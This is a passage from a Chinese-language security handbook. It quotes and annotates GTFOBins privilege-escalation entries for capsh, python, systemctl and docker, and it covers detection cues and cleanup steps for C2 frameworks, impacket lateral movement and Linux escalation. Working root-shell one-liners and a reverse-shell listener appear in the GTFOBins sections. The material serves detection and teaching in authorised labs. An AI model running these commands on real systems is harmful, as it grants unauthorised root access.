    contexts:
      sudo:
      suid:
        code: |-
          capsh --gid=0 --uid=0 --
      unprivileged:
...
```

**本库注释版**：`capsh --` 在 `sudo` 与 `unprivileged` 上下文给出一个 shell；`suid` 上下文用 `capsh --gid=0 --uid=0 --`，显式把 gid/uid 切到 0 再开 shell。前提是 sudoers 允许运行 `capsh`，或 `capsh` 被错误设置 SUID 位。

**上游原文：`_gtfobins/python` 的 `shell` 函数（第 56–70 行）**

```yaml
  shell:
  - code: |-
      python -c 'import os; os.execl("/bin/sh", "sh")'
    contexts:
      capabilities:
        code: |-
          python -c 'import os; os.setuid(0); os.execl("/bin/sh", "sh")'
        list:
        - CAP_SETUID
      sudo:
      suid:
        code: |-
          python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
        shell: false
      unprivileged:
```

**本库注释版**：普通示例用 `os.execl("/bin/sh", "sh")` 以当前权限替换为 shell；`capabilities` 上下文且程序带 `CAP_SETUID` 时，先 `os.setuid(0)` 再执行 shell；`suid` 上下文用 `sh -p` 保留有效 UID。该条目在 `socat`/`library-load`/`reverse-shell`/`download`/`upload`/`file-read`/`file-write` 下还有其它函数（第 5–92 行），其中 `reverse-shell` 的监听端示例为 `socat file:/dev/tty,raw,echo=0 tcp-listen:12345`。

**上游原文：`_gtfobins/systemctl` 全文（第 1–31 行）**

```yaml
---
functions:
  inherit:
  - code: |-
      systemctl
    contexts:
      sudo:
      suid:
      unprivileged:
    from: less
  shell:
  - code: |-
      echo '[Service]
      Type=oneshot
      ExecStart=/path/to/command
      [Install]
      WantedBy=multi-user.target' >/path/to/temp-file.service
      systemctl link /path/to/temp-file.service
      systemctl enable --now /path/to/temp-file.service
    comment: |-
      It might happen that the service is not started with `--now`, in such cases it might be necessary to manually start it.
    contexts:
      sudo:
      suid:
  - code: |-
      echo /bin/sh >/path/to/temp-file
      chmod +x /path/to/temp-file
      SYSTEMD_EDITOR=/path/to/temp-file systemctl edit basic.target
    contexts:
      sudo:
...
```

**本库注释版：逐行解释**

```text
# 示例 1（第 12–23 行）：被授予 sudo/suid 的 systemctl 可以装载任意单元文件。
echo '[Service]
Type=oneshot
ExecStart=/path/to/command
[Install]
WantedBy=multi-user.target' >/path/to/temp-file.service
# 在可写目录生成一个 oneshot 类型单元（/path/to/command 为占位路径）；ExecStart 指定服务启动时执行的命令。
systemctl link /path/to/temp-file.service     # 把临时单元链接进 systemd 的搜索路径（不改动 /etc 下原文件）。
systemctl enable --now /path/to/temp-file.service
# enable 建立 WantedBy 对应的启用链接；--now 同时立即启动。上游注释提醒：个别环境 --now 未启动时需手工 start（第 20–21 行）。
# 上下文：sudo、suid（第 22–24 行）。unprivileged 不在 shell 示例内。

# 示例 2（第 25–30 行）：利用 SYSTEMD_EDITOR。
echo /bin/sh >/path/to/temp-file ; chmod +x /path/to/temp-file    # 生成可执行脚本（占位路径）
SYSTEMD_EDITOR=/path/to/temp-file systemctl edit basic.target
# systemctl edit 会调用 $SYSTEMD_EDITOR 打开待编辑单元；sudo 上下文下该编辑器以 root 权限运行（第 29–30 行）。
# inherit（第 2–10 行）：systemctl 可经分页器（from: less）继承 less 的函数，前提是系统默认分页器为 less。
```

**其它已在库内归档且与本主题相关的条目**（本库整理，原文在 `GTFOBins/_gtfobins/`）：

| 条目 | 上游要点（行号） |
| --- | --- |
| `sudo` | `shell`：`sudo /bin/sh`；注释说明实际调用是 `sudo sudo ...`（第 3–9 行）。 |
| `pkexec` | `shell`：`pkexec /bin/sh`，上下文 `sudo`（第 3–6 行）。 |
| `crontab` | `command`：`crontab -e` 打开编辑器写入计划任务（sudo/unprivileged）；`inherit`：从 `vi` 继承编辑器功能（第 2–17 行）。 |
| `docker` | 前提是能在 `docker` 组或以 root 运行 docker；`docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh` 挂载宿主根；`--privileged` 变体可挂载宿主磁盘（第 2–44 行）。 |
| `nsenter` | `shell`：`nsenter /bin/sh`（suid 变体 `nsenter /bin/sh -p`），上下文 sudo/suid/unprivileged（第 5–14 行），与 [Linux 命名空间](../../../Linux/命名空间/README.md) 相关。 |
| `bash`、`sh` 类 | `bash` 条目含 `shell`、`suid`、`sudo` 与 `-p` 变体（3234 字节，见 `_gtfobins/bash`）。 |
| `tar`、`zip`、`unzip`、`git`、`ssh`、`socat`、`nc`、`nmap`、`less`、`vim`、`nano`、`gdb`、`make`、`env`、`find`、`xargs`、`watch` 等 | 各条目的 `shell`/`command`/`file-read`/`file-write`/`inherit` 示例；原文均在 `GTFOBins/_gtfobins/<名称>`，本表不逐条重述。 |

**检测线索**（本库补写）

- 审计与日志：`auditd` 对 `execve`、`setuid`/`setgid`、`capset` 与关键文件的监控规则（参考 [Linux 审计日志](../../../Linux/审计日志/README.md)、[Linux 审计规则与说明-Neo23x0](../../../Linux/审计日志/Linux审计规则与说明-Neo23x0/README.md)）；`sudo` 调用在 `/var/log/auth.log`、`/var/log/secure` 或 journald 中留下 `sudo: <user> : ... COMMAND=<cmd>`；`su`、`pkexec` 同样在认证日志记录。GTFOBins 类提权的特征是“被授权/被 SUID 的程序启动了 shell 或生成了新单元/计划任务”，例如 `find ... -exec /bin/sh`、`systemctl link/enable`、`crontab -e` 由非 root 会话发起后出现 root 子进程。
- 配置清点：SUID 文件清单、`getcap -r / 2>/dev/null`、`sudo -l` 的授权项；对照 [Linux 进程能力](../../../Linux/进程能力/README.md)、[Linux 文件权限](../../../Linux/文件权限/README.md)。
- 文件与持久化：`/etc/systemd/system`、`/run/systemd/system` 或链接到 `/path/to/temp-file.service` 的单元；用户 crontab 与 `/etc/cron*` 的新增条目；`docker` 组与容器挂载宿主根目录的 `docker run -v /:/mnt` 行为（守护进程事件与宿主机审计）。
- 局限：这些二进制的正常管理用途也会触发相同命令；需结合调用者身份、是否交互式 shell、父进程与时间线判断。

**清理步骤**：定位并结束被提升的 shell 及其子进程 → 删除临时 `.service`、`systemctl disable` 并移除 `link` 的单元、恢复被替换的 `SYSTEMD_EDITOR` 调用产生的配置 → 清理新增的 crontab 条目与计划任务 → 修复 SUID 位（`chmod u-s`）、移除多余 capabilities（`setcap -r`）、从 sudoers 与 sudo 组撤回过度授权、将用户移出 `docker` 组 → 若 `root` 口令或密钥可能暴露，轮换凭据 → 导出认证与审计日志并回滚快照。

**原文入口**：[GTFOBins/README.md](GTFOBins/README.md)、[GTFOBins/scope.md](GTFOBins/scope.md)、[GTFOBins/_gtfobins/find](GTFOBins/_gtfobins/find)、[GTFOBins/_gtfobins/python](GTFOBins/_gtfobins/python)、[GTFOBins/_gtfobins/systemctl](GTFOBins/_gtfobins/systemctl)。

---

## 6. 检测线索汇总（C2、横向与 Linux 提权）

| 行为（出处） | 主要观测点 | 前提或局限 |
| --- | --- | --- |
| Sliver 植入体通信与命令（第 1 节） | mTLS/HTTP(S) 信标、WireGuard UDP、DNS 隧道；Sysmon 7/8/10、进程内存、4104/AMSI、命名管道 | 通道、URI、UA 与编译产物可按目标变化；本库无 Sliver 遥测验证。 |
| Havoc Teamserver/监听器与 Demon（第 2 节） | HTTP(S) 周期性回连；休眠混淆、间接系统调用、返回地址伪造、硬件断点改写 AMSI/ETW、SMB 管道 | 上游默认示例头/URI 可改；硬件断点与 ETW 篡改需 ETW-TI 或内核遥测，普通日志不可见。 |
| 命令注入（3.2） | Web 访问日志元字符、响应时延、Web 进程派生子进程、带外 DNS/HTTP | 盲注与编码绕过需要语义/统计检测；回显型可直接看响应。 |
| 不安全文件上传（3.3） | Web 目录新增 `.htaccess`/`web.config`/`uwsgi.ini`/`.pth`；请求非常见扩展名；转换器进程派生子进程 | 依赖文件完整性监控与 Web 日志留全；图像/视频处理类漏洞需另行核对版本。 |
| psexec / smbexec / atexec（4.1、4.2、4.4） | 7045 服务安装、计划任务 106/4698、`services.exe` 或任务宿主派生 `cmd.exe`、`C:\Windows` 随机 exe、`__output_*`、`%windir%\Temp\*.tmp`、`.bat` | 服务名常随机；应按 ImagePath 模板、父进程与文件路径关联，不按单一名称。 |
| wmiexec（4.3） | `WmiPrvSE.exe` 派生 `cmd.exe`、WMI-Activity 提供程序活动、`C:\Windows\__<timestamp>` 文件 | 无 7045，较易被只盯服务的规则漏掉；WMI 事件编号需按主机核对。 |
| ntlmrelayx（4.5） | 4624 类型 3 来源异常、后续 7045/4688、5136/4662、4886/4887 | 依赖 NTLM 使用、SMB 签名/LDAP 签名状态与目录审核 SACL。 |
| lookupsid / samrdump / smbclient / mssqlclient（4.6、4.7） | 4624 类型 3、5140/5145、Sysmon 管道事件、4798/4799、SQL 登录与 `sqlservr.exe` 派生子进程 | 多数为只读或短时行为，默认审核往往不足；需提前开启相应策略。 |
| GTFOBins 类本地提权（第 5 节） | auditd `execve`/`setuid`、sudo 认证日志、新 systemd 单元、crontab 变更、容器挂载宿主根 | 正常运维也会调用同一批二进制；需以身份变化与父子关系区分。 |

规则编写与字段前提见 [Sigma 规则](../../../检测响应/Sigma规则/README.md)、[YARA 文件规则](../../../检测响应/YARA文件规则/README.md)、[主机观测](../../../检测响应/主机观测/README.md)；流量侧见 [Zeek 日志](../../../网络流量/Zeek日志/README.md)、[Suricata 流量检测](../../../网络流量/Suricata流量检测/README.md)、[HTTP 协议](../../../网络流量/HTTP协议/README.md)、[DNS 解析](../../../网络流量/DNS解析/README.md)。

---

## 7. 对照阅读顺序与统一清理

1. **先看框架说明再看检测**：Sliver 根 README 给出通道与 payload 形态，Havoc README 与 WIKI 给出组件、profile 字段与 Demon 特性；Havoc README 第 75–79 行明确不免杀，因此检测应从行为与遥测缺口入手。命令组与源码目录 README 用于理解能力面，不当作命令行手册。
2. **初始访问先读索引再读两篇完整页**：`Initial Access.md` 等是主题清单；`Command Injection/README.md` 与 `Upload Insecure Files/README.md` 保留完整正文，可对照 [命令执行边界](../../../Web安全/命令执行边界/README.md)、[文件上传](../../../Web安全/文件上传/README.md)、[WAF 与 CRS](../../../Web安全/WAF与CRS/README.md) 阅读，把上游技巧逐类映射到访问日志、进程事件与文件变化。
3. **横向执行横向对比**：把 `psexec.py`、`smbexec.py`、`wmiexec.py`、`atexec.py` 的机制放在一起看——只有 psexec/smbexec 创建服务（7045），atexec 走任务计划（106/4698），wmiexec 走 WMI（`WmiPrvSE.exe` 父进程、无服务）；输出都经文件或命名管道回传，可据此设计互补的检测规则。
4. **Linux 提权对照上下文**：阅读 GTFOBins 条目时先确认示例属于 `sudo`、`suid`、`capabilities` 还是 `unprivileged`，再判断本地是否存在对应配置（sudoers、SUID 位、文件能力），最后回到 auditd 与认证日志的可见性。

**实验结束统一清理**（本库补写）：

- 结束客户端、Teamserver/监听端、植入体与所有派生 shell/命令进程。
- 删除生成的 payload、profile 副本、`bin/` 与 `data/` 目录、loot、SMB 输出文件（`__output_*`、`__<timestamp>`、`Temp\*.tmp`、`C:\Windows\*.exe`/`.bat`）；核对服务与计划任务无残留。
- 撤销中继或枚举期间可能写入的目录对象（委派、ACL、`msDS-KeyCredentialLink`）；清理上传的 `.htaccess`/`web.config`/`uwsgi.ini`/`.pth`/webshell；移除异常 SUID、capabilities、sudoers 条目、systemd 单元与 crontab。
- 轮换实验中暴露的账户口令与密钥；回滚所有虚拟机与实验域账户；导出网络与主机日志并与工具输出分开归档。

---

## 出处、版本与许可

本文引用文件均来自本目录 2026-12-20 归档的固定提交，逐文件哈希见 [校验清单.sha256](校验清单.sha256)，完整说明见 [开源红队工具手册来源说明](../../来源说明/红队与对抗/开源红队工具手册.md)。

| 材料 | 上游仓库与固定提交 | 许可 | 本文引用位置 |
| --- | --- | --- | --- |
| sliver | BishopFox/sliver `42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819` | GPL-3.0 | `README.md` 第 5–11、15–33 行；`client/README.md` 第 5–25 行；`client/command/*/README.md` 第 5 行起（exec、generate、backdoor、c2profiles、creds、sessions、tasks、pivots、socks、shell、privilege、processes、network、registry、filesystem、loot、extensions、wasm、dllhijack、websites、builders、use） |
| Havoc | HavocFramework/Havoc `c84f7755a8b1c0f737576bdd3a0e982a296012f1` | GPL-3.0 | `README.md` 第 18、26–67、75–79 行；`teamserver/README.md` 第 8–14、15–47 行；`WIKI.MD` 第 220–246、257–298、281–354、358–407 行；`payloads/Demon/README.md` 第 1–20 行；`CREDITS.md` 第 1–15 行 |
| PayloadsAllTheThings | swisskyrepo/PayloadsAllTheThings `22a2a5f0a3016efd5ecf83d77512d5db2d01ce0a` | MIT | `Methodology and Resources/Initial Access.md` 第 1–11 行；`HTML Smuggling.md` 第 1–6 行；`Reverse Shell Cheatsheet.md` 第 1–43 行；`Bind Shell Cheatsheet.md` 第 1–13 行；`Network Pivoting Techniques.md` 第 1–29 行；`Cobalt Strike - Cheatsheet.md` 第 1–32 行；`Active Directory Attack.md` 第 1–51 行；`Command Injection/README.md` 第 5–476 行；`Upload Insecure Files/README.md` 第 1–460 行 |
| impacket | fortra/impacket `0b1d15555abfcc71c9990b84e7a50d5008488107` | 修改版 Apache | `README.md` 第 53–63、110 行；`examples/psexec.py` 第 142–204、590–596、607–629 行；`examples/smbexec.py` 第 57、136–137、178–182、209–229、278–302、322–358 行；`examples/wmiexec.py` 第 45、98、125–127、144–146、282、292–293、360–378、383–398 行；`examples/atexec.py` 第 65、125、237–238、252–253、264–295 行；`examples/ntlmrelayx.py` 第 293–301、342–355、417–430、448–470 行；`examples/lookupsid.py` 第 156–158、168、172–174 行；`examples/samrdump.py` 第 201–204、208–225 行；`examples/mssqlclient.py` 第 37–46、54–75 行；`examples/smbclient.py` 第 35–49、60–66 行 |
| GTFOBins | GTFOBins/GTFOBins.github.io `acd524623f9c406acedd2754ebd9c2431f3675ad` | GPL-3.0 | `README.md` 第 9–11 行；`scope.md` 第 7–15 行；`_gtfobins/find` 第 1–31 行；`_gtfobins/capsh` 第 1–12 行；`_gtfobins/python` 第 1–92 行；`_gtfobins/systemctl` 第 1–31 行；`_gtfobins/sudo` 第 1–10 行；`_gtfobins/pkexec` 第 1–8 行；`_gtfobins/crontab` 第 1–18 行；`_gtfobins/docker` 第 1–45 行；`_gtfobins/nsenter` 第 1–15 行 |

适用条件：上述材料面向自有或已获书面授权的隔离测试环境；C2 部署、横向执行、中继与本地提权实验只能在可回滚的实验网络和虚拟机中进行，不得用于生产系统或未授权目标。文中“本库注释版”“本库整理”“本库补写”部分不是上游原文，未在本库执行或验证；上游作者关于功能、版本或规避效果的陈述不代表本库结论。
